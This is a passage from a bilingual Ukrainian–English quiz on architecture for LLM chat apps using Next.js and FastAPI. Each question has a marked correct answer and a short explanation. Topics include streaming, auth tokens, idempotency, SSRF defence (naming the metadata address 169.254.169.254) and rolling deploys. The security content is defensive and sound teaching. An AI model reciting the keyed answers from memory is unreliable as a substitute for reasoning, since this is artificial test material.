why.en: Compose's built-in DNS works only inside its network, and the user's browser is outside it. The browser calls the public origin (the reverse proxy or the BFF), while internal addresses stay for server code only.

### Quiz: advanced

#### 1

uk: RAG, prompts і evals команди живуть у Python, а новий чат роблять на Next.js з AI SDK UI. Де розмістити LLM-логіку?
en: The team's RAG, prompts and evals live in Python, and the new chat is built on Next.js with AI SDK UI. Where should the LLM logic live?

- [ ] uk: Переписати RAG на TypeScript, щоб усе було в одній мові
  en: Rewrite RAG in TypeScript so everything is in one language
- [ ] uk: Дублювати prompts в обох сервісах і синхронізувати вручну
  en: Duplicate the prompts in both services and sync them by hand
- [x] uk: Лишити логіку в Python і віддавати потік у форматі, який читає AI SDK UI
  en: Keep the logic in Python and emit a stream in a format AI SDK UI reads
- [ ] uk: Перенести виклики моделі в браузер, а Python лишити тільки для пошуку в RAG
  en: Move model calls into the browser and keep Python only for RAG search

why.uk: Prompts, retrieval і evals мають жити поруч, інакше evals перевіряють не той код, що в production. AI SDK UI документує stream protocol, тож Python-бекенд може віддавати сумісний потік, а Next.js лише проксює й рендерить.
why.en: Prompts, retrieval and evals should live together, or the evals test code that is not in production. AI SDK UI documents its stream protocol, so a Python backend can emit a compatible stream while Next.js only proxies and renders.

#### 2

uk: Ланцюжок браузер → CDN → Next.js → FastAPI → модель. Агентні запити на 90 с обриваються на різних шарах. Який підхід найнадійніший?
en: The chain is browser → CDN → Next.js → FastAPI → model. 90-second agent requests get cut off at different layers. Which approach is most reliable?

- [ ] uk: Підняти всі timeouts до 10 хвилин
  en: Raise every timeout to 10 minutes
- [x] uk: Запускати агента фоновою задачею, а прогрес віддавати потоком з heartbeat і перепідключенням
  en: Run the agent as a background job and deliver progress as a stream with heartbeats and reconnection
- [ ] uk: Прибрати Next.js з ланцюжка й ходити з браузера прямо в FastAPI, щоб стало на один timeout менше
  en: Drop Next.js from the chain and call FastAPI from the browser directly, so there is one timeout fewer
- [ ] uk: Перемкнути на меншу модель, щоб усе вкладалося в 30 с
  en: Switch to a smaller model so everything fits in 30 s

why.uk: Кожен шар має свій timeout на тривале чи тихе зʼєднання, і всі їх не проконтролюєш. Фонова задача не залежить від зʼєднання, heartbeat-події тримають його живим, а клієнт перепідключається до прогресу за id задачі.
why.en: Every layer has its own timeout for long or idle connections, and you cannot control them all. A background job does not depend on the connection, heartbeat events keep it alive, and the client reconnects to the progress by job id.

#### 3

uk: Next.js ходить у FastAPI зі статичним спільним API-ключем і передає `user_id` у заголовку. Чим це погано і як краще?
en: Next.js calls FastAPI with a static shared API key and passes `user_id` in a header. What is wrong with this, and what is better?

- [ ] uk: Заголовки не можна передавати між сервісами; класти `user_id` у тіло запиту, бо його захищає спільний ключ
  en: Headers cannot be passed between services; put `user_id` in the request body, since the shared key protects it
- [ ] uk: Ключ треба міняти щодня, решта гаразд
  en: The key needs daily rotation; the rest is fine
- [ ] uk: Замість ключа передавати cookie сесії напряму в FastAPI
  en: Pass the session cookie straight to FastAPI instead of a key
- [x] uk: Хто має ключ, може діяти від імені будь-кого; потрібен короткоживучий підписаний токен з user, tenant і audience
  en: Whoever has the key can act as anyone; use a short-lived signed token with user, tenant and audience

why.uk: Зі статичним ключем бекенд довіряє будь-якому `user_id`, тож витік ключа чи SSRF дає доступ до всіх даних. Підписаний токен з коротким терміном і audience обмежує дію одним користувачем, одним сервісом і кількома хвилинами.
why.en: With a static key the backend trusts any `user_id`, so a leaked key or an SSRF gives access to all data. A signed token with a short lifetime and an audience limits it to one user, one service and a few minutes.

#### 4

uk: При повільній мережі користувачі двічі натискають «Надіслати», а клієнт ще й повторює запит після timeout. У базі зʼявляються дублі повідомлень і подвійні виклики моделі. Що зробити?
en: On a slow network users press "Send" twice, and the client also retries after a timeout. Duplicate messages and double model calls appear. What do you do?

- [x] uk: Генерувати id повідомлення на клієнті як idempotency key, а бекенд відкидає повтори
  en: Generate the message id on the client as an idempotency key, and the backend rejects repeats
- [ ] uk: Вимкнути retry на клієнті, щоб кожне повідомлення надсилалося на бекенд лише один раз
  en: Turn off retries on the client so that every message reaches the backend exactly once
- [ ] uk: Видаляти дублі нічним job, що шукає повідомлення з однаковим текстом у межах розмови
  en: Delete duplicates with a nightly job that finds messages with identical text within a chat
- [ ] uk: Блокувати кнопку на 10 секунд після натискання
  en: Disable the button for 10 seconds after a click

why.uk: Мережеві повтори неминучі, тож операція має бути безпечною для повторення. Стабільний id з клієнта дає бекенду впізнати повтор і повернути вже наявний результат замість нового виклику моделі; блокування кнопки допомагає UX, але не прибирає повтори з мережі.
why.en: Network retries are unavoidable, so the operation must be safe to repeat. A stable id from the client lets the backend recognise a repeat and return the existing result instead of a new model call; disabling the button helps UX but does not remove network retries.

#### 5

uk: «Зупинити» в UI перериває `fetch` до Route Handler, але логи FastAPI показують, що модель дописує відповідь до кінця. Route Handler проксює запит через `fetch(backendUrl, { method: 'POST', body })`. Що виправити насамперед?
en: "Stop" in the UI aborts the `fetch` to the Route Handler, but FastAPI logs show the model finishing the whole answer. The Route Handler proxies with `fetch(backendUrl, { method: 'POST', body })`. What do you fix first?

- [ ] uk: Додати у FastAPI timeout у 10 секунд, щоб довгі генерації обривалися самі
  en: Add a 10-second timeout in FastAPI so long generations cut themselves off
- [x] uk: Передати `request.signal` у `fetch` до бекенду, щоб abort дійшов до FastAPI
  en: Pass `request.signal` to the backend `fetch` so the abort reaches FastAPI
- [ ] uk: Надсилати з клієнта друге повідомлення «stop» у тому самому потоці відповіді
  en: Send a second "stop" message from the client inside the same response stream
- [ ] uk: Перемкнути Route Handler на Edge runtime, бо там abort передається автоматично
  en: Switch the Route Handler to the Edge runtime, since abort propagates there automatically

why.uk: Abort у браузері закриває лише зʼєднання з Route Handler, а вихідний `fetch` без signal живе далі. З `request.signal` скасування доходить до FastAPI, який помічає відключення й зупиняє виклик моделі.
why.en: An abort in the browser closes only the connection to the Route Handler, while an outgoing `fetch` without a signal keeps running. With `request.signal` the cancel reaches FastAPI, which notices the disconnect and stops the model call.

#### 6

uk: Денний бюджет токенів на користувача перевіряється перед запитом, а usage списується після. Паралельні запити й довгі відповіді дають користувачам перевищувати бюджет у рази. Як краще?
en: A per-user daily token budget is checked before a request, and usage is charged afterwards. Parallel requests and long answers let users exceed the budget several times over. What is better?

- [ ] uk: Перевіряти бюджет лише після кожної відповіді й блокувати користувача з наступного дня
  en: Check the budget only after each answer and block the user from the next day on
- [ ] uk: Рахувати токени на клієнті й надсилати цю кількість серверу разом із запитом
  en: Count the tokens on the client and send that count to the server with the request
- [ ] uk: Замінити бюджет токенів простим лімітом 10 запитів на хвилину для кожного користувача
  en: Replace the token budget with a plain limit of 10 requests per minute for every single user
- [x] uk: Атомарно резервувати вхід + `max_tokens` у спільному сховищі й потім звіряти з usage
  en: Atomically reserve input + `max_tokens` in a shared store, then settle with real usage

why.uk: Перевірка без резерву пропускає паралельні запити, бо кожен бачить ще не списаний бюджет. Резерв за верхньою оцінкою закриває гонку, `max_tokens` обмежує найгірший випадок, а після завершення різницю повертають.
why.en: A check without a reservation lets parallel requests through, since each sees budget not yet charged. Reserving an upper estimate closes the race, `max_tokens` caps the worst case, and the difference is returned once the call finishes.

#### 7

uk: Прогрес індексації передається з воркера в SSE-endpoint через in-memory EventEmitter. Локально все працює, а в production з трьома репліками клієнт часто не бачить прогресу. Чому і що робити?
en: Indexing progress goes from the worker to the SSE endpoint through an in-memory EventEmitter. Locally it works, but in production with three replicas the client often sees no progress. Why, and what do you do?

- [x] uk: SSE-зʼєднання й задача живуть на різних репліках; публікувати прогрес через Redis pub/sub
  en: The SSE connection and the job sit on different replicas; publish via Redis pub/sub
- [ ] uk: EventEmitter має стандартний ліміт слухачів; підняти `setMaxListeners` до тисячі
  en: EventEmitter has a default listener limit; raise `setMaxListeners` to a thousand or more
- [ ] uk: Load balancer ріже SSE; перейти на WebSocket, бо він завжди потрапляє на одну й ту саму репліку
  en: The load balancer cuts SSE; switch to WebSocket, since it always lands on the same replica
- [ ] uk: Реплікам бракує CPU; додати ресурсів, щоб події йшли швидше, ніж їх читають клієнти
  en: The replicas lack CPU; add resources so events are sent faster than clients read them

why.uk: In-memory події видно лише в процесі, де їх створено. Через спільний канал (Redis pub/sub, БД зі статусом задачі) будь-яка репліка з SSE-зʼєднанням бачить прогрес, а клієнт може перепідключитися й прочитати останній стан.
why.en: In-memory events are visible only in the process that created them. With a shared channel (Redis pub/sub, a DB with the job status) any replica holding the SSE connection sees the progress, and the client can reconnect and read the latest state.

#### 8

uk: Прогрес задачі читається браузерним `EventSource` прямо з FastAPI. Оскільки заголовки задати не можна, JWT передають у query-рядку URL. Чим це ризиковано і як краще?
en: Job progress is read by the browser's `EventSource` straight from FastAPI. Since headers cannot be set, the JWT goes in the URL query string. What is risky here, and what is better?

- [ ] uk: TLS шифрує query-рядок лише частково; перехід з HTTP/1.1 на HTTP/2 це виправляє
  en: The query string is only partly encrypted by TLS; switching from HTTP/1.1 to HTTP/2 fixes it
- [ ] uk: Браузер обрізає URL, довші за 256 символів; треба скоротити JWT, прибравши з нього весь підпис
  en: The browser cuts URLs longer than 256 characters; shorten the JWT by removing its signature
- [x] uk: URL з токеном осідає в логах та історії; брати cookie того ж origin або одноразовий ticket
  en: Token URLs end up in logs and history; use a same-origin cookie or a one-time ticket
- [ ] uk: Ризику немає, бо TLS шифрує весь URL, тож токен ніде й ніколи не видно
  en: There is no risk, since TLS encrypts the whole URL, so the token is never visible to anyone

why.uk: TLS захищає URL у мережі, але сервери, проксі й CDN пишуть повні URL в access logs, а браузер — в історію. Cookie через BFF на тому ж origin або короткий одноразовий ticket, привʼязаний до задачі, не дають довгоживучому токену витекти.
why.en: TLS protects the URL on the wire, but servers, proxies and CDNs write full URLs to access logs, and the browser writes them to history. A cookie through a same-origin BFF or a short one-time ticket bound to the job keeps a long-lived token from leaking.

#### 9

uk: Чат дозволяє вставити URL картинки, а бекенд завантажує її й передає multimodal-моделі. Яка загроза найсерйозніша і як захиститися?
en: The chat lets users paste an image URL, and the backend downloads it and passes it to a multimodal model. What is the most serious threat, and how do you defend?

- [ ] uk: Картинка може бути завеликою для моделі; стискати все до 100 КБ перед відправкою
  en: The image may be too large for the model; compress everything to 100 KB before sending
- [x] uk: SSRF до внутрішніх адрес; лише https, блокувати приватні IP після DNS, обмежити розмір
  en: SSRF to internal addresses; allow only https, block private IPs after DNS and cap the size
- [ ] uk: Модель може неправильно описати картинку; додати в prompt інструкцію перевіряти себе
  en: The model may describe the image wrongly; add a self-check instruction to the prompt
- [ ] uk: Посилання може згодом протухнути; про всяк випадок кешувати кожну картинку в CDN назавжди
  en: The link may expire later; cache every pasted image in the CDN forever just in case

why.uk: Бекенд, що завантажує довільний URL, можна змусити звернутися до `169.254.169.254` чи внутрішніх сервісів. Адресу перевіряють після DNS-резолву (і на кожному редиректі), обмежують схеми, розмір і тип або просять користувача завантажити файл напряму.
why.en: A backend that fetches any URL can be made to call `169.254.169.254` or internal services. The address is checked after DNS resolution (and on every redirect), schemes, size and type are limited, or the user is asked to upload the file directly.

#### 10

uk: Next.js і FastAPI деплояться незалежно. Бекенд почав віддавати в потоці новий тип події, і під час rolling deploy старий фронтенд на ньому падає. Який підхід правильний?
en: Next.js and FastAPI are deployed independently. The backend started emitting a new event type in the stream, and during a rolling deploy the old frontend crashes on it. What is the right approach?

- [ ] uk: Завжди деплоїти обидва сервіси одночасно в одному релізі, щоб їхні версії збігалися
  en: Always deploy both services at the same moment in one release so their versions match
- [ ] uk: Заборонити зміни формату потоку, доки всі користувачі не перезавантажать сторінку
  en: Forbid stream format changes until all users have reloaded the page
- [ ] uk: Додавати версію API в кожну подію й падати, якщо версія клієнта інша
  en: Add the API version to every event and fail when the client version differs
- [x] uk: Клієнт пропускає невідомі події, а нові типи вмикають лише після оновлення клієнтів
  en: Clients skip unknown events, and new event types turn on only after clients update

why.uk: Атомарний деплой двох сервісів неможливий, а відкриті вкладки годинами живуть зі старим JavaScript. Толерантний клієнт і поетапне ввімкнення нового формату (expand/contract) дають старим і новим версіям працювати одночасно.
why.en: An atomic deploy of two services is impossible, and open tabs live with old JavaScript for hours. A tolerant client and a staged rollout of the new format (expand/contract) let old and new versions work side by side.
